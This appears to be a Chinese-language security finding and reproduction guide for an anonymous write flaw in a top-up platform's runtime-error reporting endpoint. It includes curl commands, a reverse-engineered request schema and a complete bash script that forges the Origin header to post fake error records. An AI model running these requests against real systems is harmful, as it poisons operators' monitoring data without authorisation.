# POST /api/runtime-errors 零鉴权匿名写入（站点门 = 可伪造的 Origin 头）

## 适用场景 / 原理

多品牌代充/发卡平台统一后端（Go，Caddy 前置，HTTP/2）内置「前端运行时错误上报」接口。上报端本身是给浏览器用的，因此设计上不需要登录态；但服务端把它做成了：

1. **唯一的站点准入「门」只读 `Origin` 请求头**，且是「https 绝对源 + 已注册站点」逐字匹配；
2. `Origin` 是浏览器可任意设置、非浏览器客户端（curl）可任意伪造的请求头，服务端不校验 `Referer`、不校验 `X-Site-Assertion`/Cookie/Token、不做 HMAC、不回显任何服务端秘密；
3. 越过门后进入 handler 的 body 校验，校验逻辑完整复刻前端校验器（前端把校验器打进了 umi chunk），schema 严格且唯一；**校验通过即 HTTP 204 接受写入**。

结果：匿名客户端可以用一条伪造的 `Origin` 头向运营方后台的错误面板批量投递任意合法形状的「运行时错误」记录 —— 零鉴权写入 + 面向运维的存储型内容投毒面（让运维看到伪造的错误名/消息/页面/浏览器分布，干扰排障与告警判断）。

> 注意区分：这是**写面**。读面（`/api/admin/runtime-errors` 列表）需要后台会话，`GET /api/runtime-errors` 未挂载（404）。本条定级 high 的依据是「匿名写 + 直达运营后台观测面板」，不是「已造成数据泄露」。

## 前置条件

- 目标 443 可达。若域名走 CDN/被本地代理改写，用 `--resolve <host>:443:<源站IP>` 钉源站，并 `--noproxy '*'` 直连；
- **零账号、零 Cookie、零 Authorization、零站点断言、零验证码**；
- `Origin` 必须是该平台**已注册站点的 https 绝对源**（如 `https://<品牌站域>`），不能带路径、不能是 http、不能是自己乱编的域；
- body 必须是前端错误上报的**完整六字段 schema**（见下），任何字段增减都会 400。

## 复现步骤

### 步骤 0：确认面（可选，但建议先做，避免把 SPA 404 当阴性）

```bash
API=https://api.<平台域>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk -m 25 -A "$UA" --http2)

# 随机路由负控：应 404 且是后端 JSON，不是 SPA HTML
curl "${C[@]}" -o /dev/null -w 'rand=%{http_code} %{size_download}B ct=%{content_type}\n' "$API/api/zzq_nonexistent_9911"
```

判据：命中时 `/api/runtime-errors` 有独立 handler 行为（204/400/403 三态），而不是全站 SPA 兜底 HTML。

### 步骤 1：主判据 —— 合法体 + 伪造 Origin，一条命令定生死

```bash
API=https://api.<平台域>
ORIGIN=https://<品牌站域>          # 必须是已注册站点的 https 绝对源
BODY='{"app":"claude","class":"render_error","route":"/","eventId":"413941836a5e0aa6d66485a7f5c3cf4b","occurredAt":1794446076000,"context":{"online":"online","visibility":"visible","browser":"chrome","browserMajor":131,"phase":"other","errorName":"other","lifecycle":"active","lifecycleAgeMs":1234,"message":"qa-marker-1794446076"}}'

curl -sS --noproxy '*' --http2 -D - -o /dev/null \
  -X POST "$API/api/runtime-errors" \
  -H 'Content-Type: application/json' \
  -H "Origin: $ORIGIN" \
  --data-binary "$BODY" \
  -w '\n[http=%{http_code} size=%{size_download}]\n'
```

**命中判据（三条同时成立才定论）**：

| # | 请求 | 期望 | 说明 |
|---|---|---|---|
| ① | 合法体 + 白名单 Origin | **HTTP 204，SIZE=0** | 2xx 即服务端接受写入；响应头常见 `access-control-allow-origin: <ORIGIN>`、`cache-control: no-store`、`vary: Origin`、`via: 1.1 Caddy` |
| ② | 同一 body，**不带 Origin**（或带 `X-Site-Host` 但不带 Origin） | **403 / 98B** `{"success":false,"error":{"code":"FORBIDDEN","message":"当前站点不能提交异常报告。"}}` | 证明站点门存在，且唯一判定键不是 Cookie/Token |
| ③ | 同一 Origin + `{}`（或其他残缺/多余字段体） | **400 / 90B** `{"success":false,"error":{"code":"INVALID_INPUT","message":"异常报告格式无效。"}}` | 证明已越过门、进入真实 handler body 校验，不是通配 200 |

② + ③ 是必须做的负对照：只打 ① 会被「通配 200」或「前置 WAF 一律返回」骗过；有 ②③ 才能把「门是 Origin」和「写入是真的」分开证明。

### 步骤 2：证明判定键就是 Origin 逐字匹配（5 发负对照）

同一 URL、同一合法 body，只改 `Origin`：

```bash
for O in "" "https://evil-qa.example" "http://localhost:3000" "http://<品牌站域>"; do
  printf '%-32s ' "${O:-<none>}"
  curl -sS --noproxy '*' --http2 -o /dev/null -w '%{http_code} %{size_download}B\n' \
    -X POST "$API/api/runtime-errors" -H 'Content-Type: application/json' \
    ${O:+-H "Origin: $O"} --data-binary "$BODY"
done
```

预期全部 `403 98B`：
- 无 Origin → 403（带 `X-Site-Host: <品牌站域>` 也无效，说明 `X-Site-Host` 不是判定键）；
- 任意第三方域 → 403；
- `http://localhost:3000` → 403；
- **`http://<品牌站域>`（http 而非 https）→ 403** —— 说明是 `https` 绝对源逐字匹配，不是域名后缀匹配。

### 步骤 3：admin vhost 同后端（换一个 Host 再验一次）

```bash
for H in api.<平台域> admin.<平台域>; do
  printf '%-24s ' "$H"
  curl -sS --noproxy '*' --http2 -o /dev/null -w '%{http_code} %{size_download}B\n' \
    --resolve "$H:443:<源站IP>" \
    -X POST "https://$H/api/runtime-errors" \
    -H 'Content-Type: application/json' -H "Origin: https://<品牌站域>" \
    --data-binary "$BODY"
done
```

- `api.<平台域>` → 204；`admin.<平台域>` → 204 ⇒ 两 vhost 共用同一 Go 后端与同一白名单；
- 额外对照：`Origin: https://admin.<平台域>` → 403/98B ⇒ **admin 自身域不在白名单**，进一步证明判定键是 Origin 逐字匹配而非 vhost 绑定。

### 步骤 4：body schema 严格性（可选，用于排除「任意写入」的误判）

任意偏离合法体的形态都返回同一个 `400 / 90B "异常报告格式无效。"`，**无字段级提示、无 schema 泄漏**。已实测被拒形态：

```
{}  / 空串  / not-json  / []  / {"foo":"x"}  / {"message":"..."}
缺 app / 缺 class / 缺 route / 缺 eventId / 缺 occurredAt / 缺 context
含多余字段 qaExtra
class=qa_bogus_class  /  app=qa_bogus_app  /  app=admin
eventId 非 32hex  /  occurredAt 用 ISO8601 字符串
不完整 context（少于 14 个必填字段）
```

合法 schema（前端校验器逆向所得，写死即可用）：

- 顶层六字段齐全：`app` / `class` / `route` / `eventId` / `occurredAt` / `context`，**不可增减**；
- `app ∈ {chatgpt, claude, gemini, grok, portal, landing}`；
- `class` 为前端 10 类枚举之一（如 `render_error`）；
- `eventId` = `^[a-f0-9]{32}$`；
- `occurredAt` = 毫秒整数，且必须落在 **≤24h** 时间窗口内；
- `route` 必须归一化后命中前端路由表（如 `/`）；
- `context` 为 14 个必填字段的固定对象（`online` / `visibility` / `browser` / `browserMajor` / `phase` / `errorName` / `lifecycle` / `lifecycleAgeMs` / `message` 等），`message` 有 240 字符上限。

### 步骤 5：读侧负边界（避免把写面写成读面）

```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}B\n' "$API/api/runtime-errors"
# 预期 404 / 18B —— 未挂 GET，无匿名回读面
```

读取接口是管理面 `/api/admin/runtime-errors`（前端 umi chunk 内硬编码 `fetch("/api/admin/runtime-errors", {X-Admin-Token})`），需要后台会话。**拿到 admin 会话后的第一验证点**：看 `/qa-marker-*` / 自造 message 是否出现在列表里，以此把「接受写入」升级为「落库可见」。

## 完整可复制脚本

```bash
#!/usr/bin/env bash
# runtime_errors_anon_write.sh <API_HOST_URL> <SITE_ORIGIN> [RESOLVE_IP]
set -u
API="${1:?usage: $0 https://api.example.com https://site.example.com [IP]}"
ORIGIN="${2:?need site origin}"
IP="${3:-}"
RS=(); [ -n "$IP" ] && RS=(--resolve "$(printf '%s' "$API" | sed -E 's#^https?://##'):443:$IP")
C=(--noproxy '*' -sk -m 25 --http2 "${RS[@]}")
MARK="qa-marker-$(date +%s)"
EID="$(openssl rand -hex 16)"
NOW=$(( $(date +%s) * 1000 ))
BODY=$(cat <<EOF
{"app":"claude","class":"render_error","route":"/","eventId":"$EID","occurredAt":$NOW,
 "context":{"online":"online","visibility":"visible","browser":"chrome","browserMajor":131,
 "phase":"other","errorName":"other","lifecycle":"active","lifecycleAgeMs":1234,"message":"$MARK"}}
EOF
)
probe() { # $1=label $2=origin(可空)
  local o=(); [ -n "$2" ] && o=(-H "Origin: $2")
  printf '%-28s ' "$1"
  curl "${C[@]}" -o /dev/null -w '%{http_code} %{size_download}B\n' \
    -X POST "$API/api/runtime-errors" -H 'Content-Type: application/json' "${o[@]}" --data-binary "$BODY"
}
echo "marker=$MARK eventId=$EID"
probe "A 合法体+白名单Origin" "$ORIGIN"     # 期望 204 0B
probe "B 无Origin"           ""              # 期望 403 98B
probe "C 第三方Origin"        "https://evil-qa.example"   # 期望 403 98B
probe "D http非https"         "http://${ORIGIN#https://}"  # 期望 403 98B
printf '%-28s ' "E 空body(同Origin)"
curl "${C[@]}" -o /dev/null -w '%{http_code} %{size_download}B\n' \
  -X POST "$API/api/runtime-errors" -H 'Content-Type: application/json' -H "Origin: $ORIGIN" --data-binary '{}'
# 期望 400 90B
```

## 判据汇总

| 现象 | 结论 |
|---|---|
| 合法体 + 白名单 Origin → 204 空体 | 匿名写入成立（2xx = 接受语义） |
| 无 Origin / 异站 / http 源 → 403 + 固定 98B | 站点门是唯一屏障，判定键为 Origin 逐字匹配 |
| 越过门后任意畸形体 → 400 + 固定 90B | 确为真实 handler，schema 严格、无字段级泄漏 |
| admin vhost 同 Origin → 204；admin 自身 Origin → 403 | 两 vhost 同后端同白名单，可换 Host 复用同一绕过 |
| GET /api/runtime-errors → 404 | 无匿名回读面，危害在写侧（后台面板投毒） |

## 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 / 98B | ① 没带 `Origin`；② Origin 写成 http；③ Origin 带了尾斜杠或路径；④ Origin 是未注册的域名（含 admin 自身域）；⑤ 只带 `X-Site-Host`/`X-Site-Assertion` 没用 —— 判定键只有 Origin |
| 400 / 90B | body 不是完整六字段：缺 `context`、`eventId` 非 32 位小写 hex、`occurredAt` 传了字符串/秒级时间戳/超出 24h 窗口、`route` 归一化后不在前端路由表、`app`/`class` 不在枚举、多带任何字段 |
| 404 / 18B | 用了 GET；或打到了不挂该路由的实例 |
| 502 / 000 / TLS 握手失败 / 响应体被改写 | 走了本机或平台 mitm 代理 —— 必须 `curl --noproxy '*'`（Python 用 `trust_env=False` / `ProxyHandler({})`）；域名解析到 CDN 时用 `--resolve host:443:源站IP` |
| 返回几百字节 HTML / 200 但内容是 SPA 壳 | 打错域：`api.` 是业务后端，`admin.` 是后台 SPA；SPA 的 history fallback 会把任意路径回成 HTML |
| 204 但后续查不到 | 204 只证明「接受」，落库可见性需 admin 会话查 `/api/admin/runtime-errors`；本条未闭环读侧 |

## 影响边界与收尾

- **能做**：匿名批量写入符合 schema 的伪造运行时错误记录（`message` 截断至 240 字符），污染运营后台错误面板的统计与排障视图 —— 存储型内容投毒面。
- **不能做**：204 响应空体，不回吐记录 id / 堆栈 / 后端配置；`GET /api/runtime-errors` 404；写入内容受前端净化器形态与 240 字符上限约束，未验证能否注入可执行内容（不要假设 XSS）。
- 与订单 `customNote` 注入口是**两条独立链路**，不要混为一谈。
- 执行纪律：写面接口，单入口 ≤50 发、间隔 ≥5s；payload 只用 `qa-marker-<ts>` 型标记，不含外连地址、真实 JS/命令；验证完即停，不批量灌数据。